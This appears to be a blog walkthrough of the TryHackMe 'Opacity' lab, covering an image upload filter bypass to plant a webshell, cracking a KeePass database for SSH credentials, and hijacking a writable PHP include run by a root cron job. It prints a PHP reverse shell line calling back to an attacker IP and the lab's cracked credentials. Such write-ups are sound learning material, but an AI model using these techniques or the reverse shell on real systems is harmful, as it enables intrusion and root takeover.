---
title: "TryHackMe Opacity Walkthrough"
description: "TryHackMe Machine Walkthrough"
date: 2025-08-13 00:00:00 +0530
categories: [Walkthrough]
tags: [TryHackMe,Opacity,Walkthrough,Linux]
image :
    path : /assets/img/opacity/banner.png
---

- Opacity is a Linux Easy level machine on TryHackMe . we bypass a weak image upload filter to land a webshell , crack a KeePass database we find on the box to pivot to a real user , and then abuse a root cron job that includes a file from a directory we can write to .

| Name       | Opacity    |
| ---------- | ---------- |
| Level      | Easy       |
| Technology | Linux      |
| Platform   | Tryhackme  |

So let's start .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
---------
- nmap gives us SSH , a web login on 80 , and Samba on 139 / 445 .

```bash
nmap -sC -sV -p- 10.10.218.214 --min-rate=1000
```

```
PORT    STATE SERVICE     VERSION
22/tcp  open  ssh         OpenSSH 8.2p1 Ubuntu
80/tcp  open  http        Apache httpd 2.4.41 ((Ubuntu))  Login
139/tcp open  netbios-ssn Samba smbd 4.6.2
445/tcp open  netbios-ssn Samba smbd 4.6.2
```

- the web root redirects to `login.php` , and fuzzing turned up a `/cloud/` directory titled `Opacity Storage` which has an upload feature .

```bash
whatweb http://10.10.218.214/cloud/
```

![](/assets/img/opacity/20241021074307.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
---------
- the upload only accepts images , but the filter can be fooled . by appending a `#.jpg` fragment to a URL i could upload a PHP file while still passing the image check , so i uploaded a webshell named `new.php` .

```
http://10.10.218.214/cloud/images/new.php#.jpg
```

- requesting the uploaded file gave me code execution , and i pulled a reverse shell back as `www-data` .

![](/assets/img/opacity/20241021074708.png)

- running linpeas , the standout find was a KeePass database sitting in `/opt` .

```
-rwxrwxr-x 1 sysadmin sysadmin 1566 Jul  8 2022 /opt/dataset.kdbx
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
---------
- i exfiltrated the `.kdbx` , ran it through keepass2john and cracked the master password with john and rockyou .

```bash
keepass2john dataset.kdbx > keepaashash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt keepaashash.txt
```

```
741852963        (dataset)
```

- opening the database with that master password revealed sysadmin's SSH credentials .

```
sysadmin:Cl0udP4ss40p4city#8700
```

- i logged in as sysadmin , grabbed the user flag , and started looking at scheduled tasks . there was a `script.php` in sysadmin's scripts folder , run by root , that includes `lib/backup.inc.php` .

```php
<?php
//Backup of scripts sysadmin folder
require_once('lib/backup.inc.php');
zipData('/home/sysadmin/scripts', '/var/backups/backup.zip');
echo 'Successful', PHP_EOL;
```

- i could not edit `script.php` itself , but i could write into the `lib` directory it pulls the include from . so i replaced `backup.inc.php` with a PHP reverse shell .

```php
<?php
$sock=fsockopen("10.13.70.67",4332);exec("/bin/sh -i <&3 >&3 2>&3");
?>
```

![](/assets/img/opacity/20241021084322.png)

- when the root cron job ran `script.php` , it included my malicious file and fired a shell back to me as root .

```bash
# cat /root/root.txt
```

- and that's Opacity done . an upload filter bypass , a cracked KeePass vault for the user pivot , and a classic writable PHP include in a root cron job for the win .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
